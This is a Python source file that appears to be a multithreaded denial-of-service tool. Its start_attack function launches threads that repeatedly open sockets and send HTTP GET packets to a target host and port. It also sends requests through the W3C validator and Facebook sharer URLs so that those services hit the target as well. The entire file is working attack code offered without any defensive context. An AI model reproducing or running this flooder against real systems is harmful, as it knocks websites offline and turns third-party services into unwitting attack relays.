
from queue import Queue
import time, sys, socket, threading, random, urllib.request

uagent = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "Mozilla/5.0 (X11; Ubuntu; Linux i686; rv:26.0) Gecko/20100101 Firefox/26.0"
]

bots = [
    "http://validator.w3.org/check?uri=",
    "http://www.facebook.com/sharer/sharer.php?u="
]

data = """Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-us,en;q=0.5
Accept-Encoding: gzip,deflate
Accept-Charset: ISO-8859-1,utf-8;q=0.7,*;q=0.7
Keep-Alive: 115
Connection: keep-alive
"""

q = Queue()
w = Queue()

def bot_hammering(url):
    try:
        while True:
            req = urllib.request.urlopen(urllib.request.Request(url, headers={'User-Agent': random.choice(uagent)}))
            print("Bot is hammering...")
            time.sleep(.1)
    except:
        time.sleep(.1)

def down_it(host, port, item):
    try:
        while True:
            packet = str("GET / HTTP/1.1\nHost: "+host+"\n\nUser-Agent: "+random.choice(uagent)+"\n"+data).encode('utf-8')
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((host, int(port)))
            if s.sendto(packet, (host, int(port))):
                s.shutdown(1)
                print("Packet sent!")
            else:
                s.shutdown(1)
            time.sleep(.1)
    except socket.error:
        print("Connection failed")
        time.sleep(.1)

def dos_worker(host, port):
    while True:
        item = q.get()
        down_it(host, port, item)
        q.task_done()

def bot_worker(host):
    while True:
        item = w.get()
        bot_hammering(random.choice(bots) + "http://" + host)
        w.task_done()

def start_attack(host, port, turbo):
    for i in range(int(turbo)):
        t = threading.Thread(target=dos_worker, args=(host, port))
        t.daemon = True
        t.start()
        t2 = threading.Thread(target=bot_worker, args=(host,))
        t2.daemon = True
        t2.start()
    item = 0
    while True:
        if item > 1800:
            item = 0
            time.sleep(.1)
        item += 1
        q.put(item)
        w.put(item)
